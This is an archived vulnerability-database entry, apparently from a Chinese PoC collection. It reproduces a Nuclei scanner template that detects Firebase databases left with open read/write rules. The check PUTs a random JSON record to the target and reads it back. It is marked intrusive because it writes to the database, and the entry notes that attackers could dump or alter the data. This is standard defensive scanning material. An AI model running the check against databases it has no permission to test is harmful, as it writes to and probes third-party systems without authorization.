---
title: 'insecure-firebase-database: Insecure Firebase Database'
cve: ''
severity: 高危
type: ''
vendor: ''
product: FIREBASE DATABASE
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/google/insecure-firebase-database.yaml
biupoc_url: https://poc.biu.life/ti/bLE39069NWGJ8qpmbq2Nf1GgaU-WTbA8tfafzkv76wqB-CKXc5Ocl2OI-imSYAk2Jn0mRq6iHWtgNR_9
references:
- https://github.com/tauh33dkhan/Hacking-Insecure-Firebase-Database
- https://firebase.google.com/docs/rules/insecure-rules
- https://medium.com/@mscmkn/allsafe-android-pentesting-part-4-firebase-database-insecure-rules-f23dae468460
- https://stackoverflow.com/questions/51392059/firebase-email-saying-my-realtime-database-has-insecure-rules
- https://firebase.google.com/docs/firestore/security/insecure-rules
- https://saligrama.io/blog/firebase-insecure-by-default/
- https://github.com/MuhammadKhizerJaved/Insecure-Firebase-Exploit
- https://www.invicti.com/web-application-vulnerabilities/firebase-database-accessible-without-authentication
- https://www.wattlecorp.com/firebase-database-in-a-web-application/
- https://blog.securitybreached.org/2020/02/04/exploiting-insecure-firebase-database-bugbounty/
---

# insecure-firebase-database: Insecure Firebase Database

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bLE39069NWGJ8qpmbq2Nf1GgaU-WTbA8tfafzkv76wqB-CKXc5Ocl2OI-imSYAk2Jn0mRq6iHWtgNR_9) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：FIREBASE DATABASE
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

If the owner of the app have set the security rules as true for both "read" & "write" an attacker can probably dump database and write his own data to firebase database.

## PoC

```yaml
id: insecure-firebase-database

info:
  name: Insecure Firebase Database
  author: rafaelwdornelas
  severity: high
  description: If the owner of the app have set the security rules as true for both "read" & "write" an attacker can probably dump database and write his own data to firebase database.
  reference:
    - https://blog.securitybreached.org/2020/02/04/exploiting-insecure-firebase-database-bugbounty
  metadata:
    verified: true
    max-request: 2
  tags: firebase,google,misconfig,intrusive,vuln

http:
  - raw:
      - |
        PUT /{{randstr}}.json HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"id":"insecure-firebase-database"}
      - |
        GET /{{randstr}}.json HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body_2
        words:
          - '{"id":"insecure-firebase-database"}'

      - type: word
        part: header
        words:
          - "application/json"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100d5bde23dfa0675773730f2d04d376a36dcf0566b9d18b4b9313ac86986b120ca022008dc50d3790557a1d7c4b28f3ada87bfd183c34ff92aff20dedfd3a49793549a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_insecure-firebase-database-insecure-firebase-database.yaml`](../../pocs/2025/2025_insecure-firebase-database-insecure-firebase-database.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/google/insecure-firebase-database.yaml
- https://github.com/tauh33dkhan/Hacking-Insecure-Firebase-Database
- https://firebase.google.com/docs/rules/insecure-rules
- https://medium.com/@mscmkn/allsafe-android-pentesting-part-4-firebase-database-insecure-rules-f23dae468460
- https://stackoverflow.com/questions/51392059/firebase-email-saying-my-realtime-database-has-insecure-rules
- https://firebase.google.com/docs/firestore/security/insecure-rules
- https://saligrama.io/blog/firebase-insecure-by-default/
- https://github.com/MuhammadKhizerJaved/Insecure-Firebase-Exploit
- https://www.invicti.com/web-application-vulnerabilities/firebase-database-accessible-without-authentication
- https://www.wattlecorp.com/firebase-database-in-a-web-application/
- https://blog.securitybreached.org/2020/02/04/exploiting-insecure-firebase-database-bugbounty/
